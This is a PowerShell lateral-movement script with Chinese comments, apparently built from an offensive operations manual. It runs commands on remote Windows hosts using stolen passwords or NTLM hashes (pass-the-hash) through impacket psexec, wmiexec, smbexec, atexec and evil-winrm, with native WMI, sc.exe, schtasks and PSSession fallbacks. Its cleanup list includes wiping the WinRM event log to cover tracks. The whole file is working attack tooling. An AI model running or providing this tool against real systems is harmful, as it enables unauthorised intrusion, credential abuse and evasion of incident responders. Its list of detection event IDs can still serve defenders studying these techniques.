<#
.SYNOPSIS
    lateral.ps1 — 横向执行封装：psexec / wmiexec / smbexec / atexec / winrm
                 （impacket 优先，缺失时回退 PowerShell 原生方式）

.DESCRIPTION
    来源作战卡：post-exp-ops/credential-lateral/CREDENTIAL-LATERAL-MANUAL.md
      §3.1 psexec.py（服务创建，最稳最响）
      §3.2 wmiexec.py（WMI 进程创建，无服务落地）
      §3.3 smbexec.py（半交互，服务 + cmd）
      §3.4 atexec.py（计划任务）
      §3.5 evil-winrm（5985/5986）
      §3.8 哈希传递（-hashes :NTLM，PtH）
      §0   通用前置：先 nxc smb/winrm/ldap 确认凭据有效与端口可达

    执行顺序：
      1. 凭据格式校验（Hash 必须 32 位 hex；Pass 与 Hash 至少给一个）
      2. 目标端口连通性探测（按方法查 135/445/5985/5986）
      3. 有 impacket（脚本在 PATH，或 python -c "import impacket" 成功）→ 走 impacket
      4. 否则走原生回退：winrm=New-PSSession / wmi=Invoke-WmiMethod / 计划任务=schtasks /s
         注意：原生回退除 winrm/schtasks 外都复用当前 Windows 登录上下文（sc.exe \\host 无法显式传密码），
         hash 认证只有 impacket / evil-winrm 一路能走。

    触发日志事件 ID（检测面，卡 §3.1–§3.5）：
      psexec  7045（服务安装，PSEXESVC）、4697（需审核策略）、Sysmon 13（Services\PSEXESVC 注册表）、
              Sysmon 1（PSEXESVC.exe → cmd.exe）、文件 C:\Windows\PSEXESVC.exe
      wmiexec 4688（WmiPrvSE.exe 拉起 cmd.exe/powershell.exe，强信号）、Sysmon 1、Sysmon 11（ADMIN$\__*）、
              WMI-Activity 5857/5860/5861
      smbexec 7045（服务名随机，ImagePath 为 %COMSPEC%）、7000/7009（服务启动失败）、
              4688（services.exe → cmd.exe）、Sysmon 11（%TEMP%\execute.bat / __output）
      atexec  4698（计划任务创建）、TaskScheduler/Operational 106（已注册）、200/201（动作执行）、
              Sysmon 11（C:\Windows\Temp\*.tmp）
      winrm   4103/4104（PowerShell 模块/脚本块日志，最有价值）、WinRM/Operational 91（会话创建）、
              4624 type 3 + 4688 wsmprovhost.exe

.PARAMETER Target
    目标 IP 或主机名。

.PARAMETER Method
    wmiexec | psexec | smbexec | winrm | atexec

.PARAMETER Command
    远程执行的命令，例如 "whoami /all"。

.PARAMETER User
    用户名（域账户配合 -Domain）。

.PARAMETER Pass
    明文口令。

.PARAMETER Hash
    32 位 NTLM hash（PtH，卡 §3.8）。与 -Pass 二选一，同时给时以 -Hash 为准。

.PARAMETER Domain
    域，默认 "."（本地账户）。

.PARAMETER Port
    显式端口；winrm 缺省 5985，给 5986 自动启用 SSL+跳过证书校验。

.PARAMETER Out
    结果与日志目录，默认 .\lateral-out。

.PARAMETER WhatIf
    只打印将要执行的命令，不实际执行。

.EXAMPLE
    .\lateral.ps1 -Target 10.0.0.5 -Method wmiexec -Command "whoami /all" -User administrator -Pass 'P@ssw0rd'
    .\lateral.ps1 -Target 10.0.0.5 -Method psexec -Command "whoami" -Domain CORP -User svc_sql -Hash 5fbc3d5fec8206a30f4b97c473f6d1f0
    .\lateral.ps1 -Target dc01.corp.local -Method winrm -Command "ipconfig /all" -User alice -Pass 'x' -Port 5986 -WhatIf

.NOTES
    清理（卡对应小节）：psexec → sc.exe stop/delete PSEXESVC + 删 C:\Windows\PSEXESVC.exe；
    wmiexec → 删 C:\Windows\Temp\__*；smbexec → 删服务 + %TEMP%\execute.bat/__output；
    atexec → schtasks /delete /tn <TaskName> /f + 删 C:\Windows\Temp\*.tmp。
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)][string]$Target,
    [Parameter(Mandatory = $true)]
    [ValidateSet('wmiexec', 'psexec', 'smbexec', 'winrm', 'atexec')]
    [string]$Method,
    [Parameter(Mandatory = $true)][string]$Command,
    [string]$User,
    [string]$Pass,
    [string]$Hash,
    [string]$Domain = ".",
    [int]$Port = 0,
    [string]$Out = ".\lateral-out",
    [switch]$WhatIf
)

$ErrorActionPreference = 'Continue'
$script:LogFile = $null

function Write-Log {
    param(
        [string]$Message,
        [ValidateSet('INFO', 'WARN', 'SKIP', 'ERROR', 'RUN')]
        [string]$Level = 'INFO'
    )
    $line = "[{0}] [{1,-5}] {2}" -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $Level, $Message
    switch ($Level) {
        'WARN'  { Write-Host $line -ForegroundColor Yellow }
        'SKIP'  { Write-Host $line -ForegroundColor DarkGray }
        'ERROR' { Write-Host $line -ForegroundColor Red }
        'RUN'   { Write-Host $line -ForegroundColor Cyan }
        default { Write-Host $line }
    }
    if ($script:LogFile) {
        try { Add-Content -Path $script:LogFile -Value $line -Encoding UTF8 -ErrorAction SilentlyContinue } catch { }
    }
}

function Test-TcpPort {
    param([string]$Name, [int]$TcpPort, [int]$TimeoutMs = 1500)
    $client = New-Object System.Net.Sockets.TcpClient
    try {
        $iar = $client.BeginConnect($Name, $TcpPort, $null, $null)
        if (-not $iar.AsyncWaitHandle.WaitOne($TimeoutMs, $false)) { return $false }
        $client.EndConnect($iar)
        return $true
    } catch {
        return $false
    } finally {
        $client.Close()
    }
}

function Get-CredObject {
    if (-not $Pass) {
        throw '原生回退需要 -Pass（Windows 原生路径不支持纯 NTLM hash 认证）'
    }
    $sec = ConvertTo-SecureString $Pass -AsPlainText -Force
    return New-Object System.Management.Automation.PSCredential("${Domain}\${User}", $sec)
}

# 卡 §0.1 / §0：impacket 是否可用（脚本在 PATH 或 python 能 import）
function Get-PythonExe {
    foreach ($n in @('python', 'python3', 'py')) {
        $c = Get-Command $n -ErrorAction SilentlyContinue
        if ($c) { return $c.Source }
    }
    return $null
}

function Find-ImpacketCommand {
    param([string]$Name)
    $scriptName = "$Name.py"
    $py = Get-PythonExe
    $c = Get-Command $scriptName -ErrorAction SilentlyContinue
    if ($c) {
        # Windows 上 .py 直接调用依赖文件关联，显式交给解释器更稳
        if ($py -and $c.Source -like '*.py') {
            return [pscustomobject]@{ Kind = 'script(python)'; Exe = $py; Pre = @($c.Source) }
        }
        return [pscustomobject]@{ Kind = 'script'; Exe = $c.Source; Pre = @() }
    }
    if ($py) {
        $null = & $py -c "import impacket" 2>&1
        if ($LASTEXITCODE -eq 0) {
            return [pscustomobject]@{ Kind = 'module'; Exe = $py; Pre = @('-m', "impacket.$Name") }
        }
    }
    return $null
}

function Read-RemoteFileViaAdmin {
    param([string]$RemotePath)
    # C:\Windows\Temp\x.txt → \\target\C$\Windows\Temp\x.txt
    $share = ($RemotePath -replace '^(\w):', '$1$')
    $unc = "\\$Target\$share"
    if ($WhatIf) {
        Write-Log ("[WhatIf] Get-Content -LiteralPath '{0}'" -f $unc)
        return
    }
    try {
        Write-Log ("读回 {0}" -f $unc) 'RUN'
        Get-Content -LiteralPath $unc -ErrorAction Stop | ForEach-Object { Write-Host $_ }
    } catch {
        Write-Log ("读回失败（445/ADMIN$ 不可达或已被清理）: {0}" -f $_.Exception.Message) 'WARN'
    }
}

# --------------------------------------------------------------------------- #
# 原生回退：winrm（卡 §3.5，New-PSSession 等价 evil-winrm）
# --------------------------------------------------------------------------- #
function Invoke-NativeWinRM {
    param([int]$WinRmPort = 0)
    if ($Hash -and -not $Pass) {
        throw 'WinRM 原生回退只认口令（无密码纯 hash 走不了 WSMan）；hash 场景用 evil-winrm -H 或 -Method wmiexec'
    }
    $cred = Get-CredObject
    $opt = @{ ComputerName = $Target; Credential = $cred; ErrorAction = 'Stop' }
    if ($WinRmPort -gt 0) { $opt['Port'] = $WinRmPort } else { $WinRmPort = 5985 }
    if ($WinRmPort -eq 5986) {
        $opt['UseSSL'] = $true
        $opt['SessionOption'] = New-PSSessionOption -SkipCACheck -SkipCNCheck -SkipRevocationCheck
    }
    if ($WhatIf) {
        Write-Log ("[WhatIf] New-PSSession -ComputerName {0} -Port {1} ; Invoke-Command -ScriptBlock {{ cmd.exe /c {2} }}" -f $Target, $WinRmPort, $Command)
        return
    }
    Write-Log ("New-PSSession -ComputerName {0} -Port {1}" -f $Target, $WinRmPort) 'RUN'
    $sess = New-PSSession @opt
    try {
        Invoke-Command -Session $sess -ScriptBlock { param($c) & cmd.exe /c $c } -ArgumentList $Command |
            ForEach-Object { Write-Host $_ }
    } finally {
        Remove-PSSession -Session $sess -ErrorAction SilentlyContinue
    }
}

# --------------------------------------------------------------------------- #
# 原生回退：WMI（卡 §3.2，Invoke-WmiMethod + ADMIN$ 读回输出）
# --------------------------------------------------------------------------- #
function Invoke-NativeWMI {
    $cred = Get-CredObject
    $stamp = [guid]::NewGuid().ToString('N').Substring(0, 6)
    $remoteOut = "C:\Windows\Temp\__lat_$stamp.txt"
    $cmdline = "cmd.exe /c $Command > $remoteOut 2>&1"
    if ($WhatIf) {
        Write-Log ("[WhatIf] Invoke-WmiMethod -Class Win32_Process -Name Create -ComputerName {0} -ArgumentList '{1}'" -f $Target, $cmdline)
        return
    }
    Write-Log ("Win32_Process.Create :: {0}" -f $cmdline) 'RUN'
    $r = Invoke-WmiMethod -Class Win32_Process -Name Create -ComputerName $Target -Credential $cred -ArgumentList @($cmdline) -ErrorAction Stop
    if ($r) { Write-Log ("ReturnValue={0} ProcessId={1}（0 = 已创建）" -f $r.ReturnValue, $r.ProcessId) }
    Start-Sleep -Seconds 3
    Read-RemoteFileViaAdmin -RemotePath $remoteOut
    Write-Log ("清理（卡 §3.2）: Invoke-WmiMethod ... -ArgumentList 'cmd.exe /c del {0}'" -f $remoteOut)
}

# --------------------------------------------------------------------------- #
# 原生回退：服务创建（卡 §3.1/§3.3，sc.exe \\host，复用当前会话凭据）
# --------------------------------------------------------------------------- #
function Invoke-NativeService {
    param([ValidateSet('psexec', 'smbexec')][string]$Style)
    $svc = 'lat' + [guid]::NewGuid().ToString('N').Substring(0, 6)
    $remoteOut = "C:\Windows\Temp\__$svc.txt"
    if ($Style -eq 'smbexec') {
        $bin = "cmd.exe /Q /c $Command > $remoteOut 2>&1"
    } else {
        $bin = "cmd.exe /c $Command > $remoteOut 2>&1"
    }
    if ($WhatIf) {
        Write-Log ("[WhatIf] sc.exe \\{0} create {1} binPath= '{2}' start= demand" -f $Target, $svc, $bin)
        Write-Log ("[WhatIf] sc.exe \\{0} start {1} ; sc.exe \\{0} delete {1}" -f $Target, $svc)
        return
    }
    Write-Log ("sc.exe \\{0} create {1} binPath= '{2}' start= demand" -f $Target, $svc, $bin) 'RUN'
    & sc.exe "\\$Target" create $svc 'binPath=' $bin 'start=' 'demand' 2>&1 | ForEach-Object { Write-Host $_ }
    Write-Log ("sc.exe \\{0} start {1}" -f $Target, $svc) 'RUN'
    & sc.exe "\\$Target" start $svc 2>&1 | ForEach-Object { Write-Host $_ }
    Start-Sleep -Seconds 4
    Read-RemoteFileViaAdmin -RemotePath $remoteOut
    Write-Log ("sc.exe \\{0} delete {1}" -f $Target, $svc) 'RUN'
    & sc.exe "\\$Target" delete $svc 2>&1 | ForEach-Object { Write-Host $_ }
    Write-Log ("服务路径依赖当前 Windows 登录上下文对 {0} 有管理员权限（sc.exe 不能显式传密码）" -f $Target) 'WARN'
}

# --------------------------------------------------------------------------- #
# 原生回退：计划任务（卡 §3.4，schtasks /s /u /p）
# --------------------------------------------------------------------------- #
function Invoke-NativeAt {
    if (-not $Pass) {
        throw 'schtasks /s /u /p 需要 -Pass'
    }
    $tn = 'lat' + [guid]::NewGuid().ToString('N').Substring(0, 6)
    $remoteOut = "C:\Windows\Temp\__$tn.txt"
    $tr = "cmd.exe /c $Command > $remoteOut 2>&1"
    $credArgs = @('/s', $Target, '/u', "${Domain}\${User}", '/p', $Pass)
    if ($WhatIf) {
        Write-Log ("[WhatIf] schtasks /s {0} /u {1}\{2} /p *** /create /tn {3} /tr '{4}' /sc once /st 00:00 /f" -f $Target, $Domain, $User, $tn, $tr)
        Write-Log ("[WhatIf] schtasks /s {0} /u {1}\{2} /p *** /run /tn {3}" -f $Target, $Domain, $User, $tn)
        return
    }
    Write-Log ("schtasks /create /tn {0} /tr '{1}'" -f $tn, $tr) 'RUN'
    & schtasks.exe @credArgs /create /tn $tn /tr $tr /sc once /st 00:00 /f 2>&1 | ForEach-Object { Write-Host $_ }
    Write-Log ("schtasks /run /tn {0}" -f $tn) 'RUN'
    & schtasks.exe @credArgs /run /tn $tn 2>&1 | ForEach-Object { Write-Host $_ }
    Start-Sleep -Seconds 6
    Read-RemoteFileViaAdmin -RemotePath $remoteOut
    Write-Log ("清理（卡 §3.4）: schtasks /delete /tn {0} /f" -f $tn) 'RUN'
    & schtasks.exe @credArgs /delete /tn $tn /f 2>&1 | ForEach-Object { Write-Host $_ }
}

# --------------------------------------------------------------------------- #
# 检测面对照（卡 §3.1–§3.5，运行时回显一遍）
# --------------------------------------------------------------------------- #
$DetectMap = @{
    'psexec'  = @('7045  System 服务安装（PSEXESVC）', '4697  Security 服务安装（需审核策略）',
                  'Sysmon 13  HKLM\SYSTEM\CurrentControlSet\Services\PSEXESVC',
                  'Sysmon 1  PSEXESVC.exe → cmd.exe', '文件 C:\Windows\PSEXESVC.exe')
    'wmiexec' = @('4688  WmiPrvSE.exe 为父进程拉起 cmd.exe/powershell.exe（强信号）',
                  'Sysmon 1 同父子关系', 'Sysmon 11  ADMIN$\__* 或 C:\Windows\Temp\__*',
                  'WMI-Activity 5857/5860/5861')
    'smbexec' = @('7045  服务名随机、ImagePath 为 %COMSPEC% / cmd.exe /Q /c', '7000/7009 服务启动失败',
                  '4688  services.exe → cmd.exe', 'Sysmon 11  %TEMP%\execute.bat / __output')
    'atexec'  = @('4698  计划任务创建', 'TaskScheduler/Operational 106 任务已注册',
                  'TaskScheduler/Operational 200/201 动作执行', 'Sysmon 11  C:\Windows\Temp\*.tmp')
    'winrm'   = @('4103/4104  PowerShell 模块/脚本块日志（明文脚本）', 'WinRM/Operational 91 会话创建',
                  '4624 type 3 + 4688 wsmprovhost.exe', '网络侧 5985 明文 HTTP + WSMAN User-Agent')
}

# --------------------------------------------------------------------------- #
# 主流程
# --------------------------------------------------------------------------- #
Write-Host ''
Write-Log ("lateral.ps1  target={0}  method={1}  user={2}  domain={3}  auth={4}" -f `
    $Target, $Method, $User, $Domain, $(if ($Hash) { 'NTLM hash' } else { 'password' }))

# --- 1. 凭据格式 ---
if (-not $User) {
    Write-Log '缺少 -User' 'ERROR'
    exit 2
}
if (-not $Pass -and -not $Hash) {
    Write-Log '缺少凭据：-Pass 或 -Hash 必须给一个' 'ERROR'
    exit 2
}
if ($Hash -and ($Hash -notmatch '^[0-9a-fA-F]{32}$')) {
    Write-Log ("-Hash 格式不对（需 32 位 hex，当前 {0} 位）: {1}" -f $Hash.Length, $Hash) 'ERROR'
    exit 2
}
if ($Hash -and $Pass) {
    Write-Log '-Pass 与 -Hash 同时给出 → 以 -Hash 为准（卡 §3.8 PtH）' 'WARN'
}
if ($Pass -and $Pass -match '[@\s]') {
    Write-Log '口令含 @ 或空格：impacket 的 DOMAIN/user:pass@host 单串会在第一个 @ / 空格处断开，改用 -Hash（PtH）或换成转义形式' 'WARN'
}

# --- 2. 端口前置检查 ---
$ports = switch ($Method) {
    'wmiexec' { @(135, 445) }
    'psexec'  { @(445) }
    'smbexec' { @(445) }
    'atexec'  { @(445) }
    'winrm'   { if ($Port -gt 0) { @($Port) } else { @(5985, 5986) } }
}
$openPorts = @()
foreach ($p in $ports) {
    if (Test-TcpPort -Name $Target -TcpPort $p) {
        Write-Log ("端口 {0}:{1} 可达" -f $Target, $p)
        $openPorts += $p
    } else {
        Write-Log ("端口 {0}:{1} 不可达" -f $Target, $p) 'WARN'
    }
}
if ($openPorts.Count -eq 0) {
    Write-Log ("{0} 全部候选端口不可达（{1}）→ 先确认路由/防火墙/服务状态" -f $Target, ($ports -join ',')) 'ERROR'
    exit 3
}

# --- 3. 输出目录 ---
if (-not $WhatIf) {
    if (-not (Test-Path -LiteralPath $Out)) { New-Item -ItemType Directory -Path $Out -Force | Out-Null }
    $Out = (Resolve-Path -LiteralPath $Out).Path
    $stamp = Get-Date -Format 'yyyyMMdd-HHmmss'
    $script:LogFile = Join-Path $Out (("lateral-{0}-{1}.log" -f $Method, $stamp))
    Write-Log ("日志 {0}" -f $script:LogFile)
}

# --- 4. 执行 ---
# 回显用：含空格的参数补引号，日志里能直接复制粘贴复现
function Format-CliArgs {
    param([string[]]$ArgList)
    $parts = @()
    foreach ($a in $ArgList) {
        if ($null -eq $a) { continue }
        if ($a -match '\s') { $parts += ('"{0}"' -f $a) } else { $parts += $a }
    }
    return ($parts -join ' ')
}

$usedPath = 'unknown'
try {
    if ($Method -eq 'winrm') {
        $ew = Get-Command evil-winrm -ErrorAction SilentlyContinue
        if ($ew) {
            $usedPath = 'evil-winrm'
            $cliArgs = @('-i', $Target, '-u', $User)
            if ($Hash) { $cliArgs += @('-H', $Hash) } else { $cliArgs += @('-p', $Pass) }
            if ($Port -gt 0) {
                $cliArgs += @('-P', "$Port")
                if ($Port -eq 5986) { $cliArgs += '-S' }
            }
            $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($Command))
            $cliArgs += @('-c', $b64)
            if ($WhatIf) {
                Write-Log ("[WhatIf] {0} {1}" -f $ew.Source, (Format-CliArgs -ArgList $cliArgs))
            } else {
                Write-Log ("{0} {1}" -f $ew.Source, (Format-CliArgs -ArgList $cliArgs)) 'RUN'
                & $ew.Source @cliArgs 2>&1 | ForEach-Object { Write-Host $_ }
            }
        } else {
            $usedPath = 'native-NewPSSession'
            Invoke-NativeWinRM -WinRmPort $Port
        }
    } else {
        $imp = Find-ImpacketCommand -Name $Method
        if ($imp) {
            $usedPath = "impacket:$($imp.Kind)"
            if ($Pass) { $tgtSpec = "${Domain}/${User}:${Pass}@${Target}" }
            else { $tgtSpec = "${Domain}/${User}@${Target}" }
            $cliArgs = @()
            $cliArgs += $imp.Pre
            if ($Hash) { $cliArgs += @('-hashes', ":$Hash") }
            $cliArgs += $tgtSpec
            $cliArgs += $Command
            if ($WhatIf) {
                Write-Log ("[WhatIf] {0} {1}" -f $imp.Exe, (Format-CliArgs -ArgList $cliArgs))
            } else {
                Write-Log ("{0} {1}" -f $imp.Exe, (Format-CliArgs -ArgList $cliArgs)) 'RUN'
                & $imp.Exe @cliArgs 2>&1 | ForEach-Object { Write-Host $_ }
                Write-Log ("impacket 退出码 {0}" -f $LASTEXITCODE)
            }
        } else {
            Write-Log '未找到 impacket（python -c "import impacket" 失败，PATH 里也没有 *.py）→ 原生回退' 'WARN'
            switch ($Method) {
                'wmiexec' { $usedPath = 'native-InvokeWmiMethod'; Invoke-NativeWMI }
                'psexec'  { $usedPath = 'native-sc.exe'; Invoke-NativeService -Style 'psexec' }
                'smbexec' { $usedPath = 'native-sc.exe'; Invoke-NativeService -Style 'smbexec' }
                'atexec'  { $usedPath = 'native-schtasks'; Invoke-NativeAt }
            }
        }
    }
} catch {
    Write-Log ("执行异常: {0}" -f $_.Exception.Message) 'ERROR'
}

# --- 5. 检测面回显 ---
Write-Log ("执行路径: {0}" -f $usedPath)
Write-Log '--- 本次手法会留下的日志事件 ID（卡 §3 / §六 检测对照表）---'
foreach ($evt in $DetectMap[$Method]) { Write-Log ("  {0}" -f $evt) }

$cleanup = switch ($Method) {
    'psexec'  { @('sc.exe stop PSEXESVC', 'sc.exe delete PSEXESVC', 'Remove-Item C:\Windows\PSEXESVC.exe -Force') }
    'smbexec' { @('Get-Service FakeSvc | sc.exe delete', 'Remove-Item C:\Windows\Temp\execute.bat,C:\Windows\Temp\__output -Force') }
    'wmiexec' { @('Remove-Item C:\Windows\Temp\__* -Force', "Get-CimInstance Win32_Process -Filter ""Name='WmiPrvSE.exe'"" | Stop-Process -Force") }
    'atexec'  { @('schtasks /delete /tn <TaskName> /f', 'Remove-Item C:\Windows\Temp\*.tmp -Force') }
    'winrm'   { @('Remove-Item C:\Windows\Temp\tool.exe -Force', 'wevtutil cl "Microsoft-Windows-WinRM/Operational"') }
}
Write-Log '--- 清理命令（卡对应小节）---'
foreach ($c in $cleanup) { Write-Log ("  {0}" -f $c) }
Write-Log '===== 结束 ====='
exit 0
